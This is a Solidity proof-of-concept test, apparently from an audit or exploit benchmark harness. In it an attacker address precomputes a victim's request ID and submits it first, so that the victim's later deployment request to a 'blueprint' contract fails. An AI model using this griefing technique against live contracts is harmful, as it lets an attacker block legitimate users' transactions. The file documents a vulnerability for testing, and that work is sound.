// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 projectId1 = bytes32(uint256(1));
        string memory base64Proposal1 = "base64Proposal1";
        string memory serverURL1 = "serverURL1";
        bytes32 requestID = keccak256(
            abi.encodePacked(block.timestamp, victim, base64Proposal1, block.chainid, projectId1, uint256(0))
        );

        vm.prank(victim);
        bool okBefore = _probe(
            "ownerRetryDeployment",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector,
                projectId1,
                base64Proposal1,
                serverURL1
            )
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId1, requestID);

        vm.prank(victim);
        bool okAfter = _probe(
            "ownerRetryDeployment",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector,
                projectId1,
                "base64Proposal2",
                "serverURL2"
            )
        );
        assertFalse(okAfter, "after probe succeeded");
    }
}
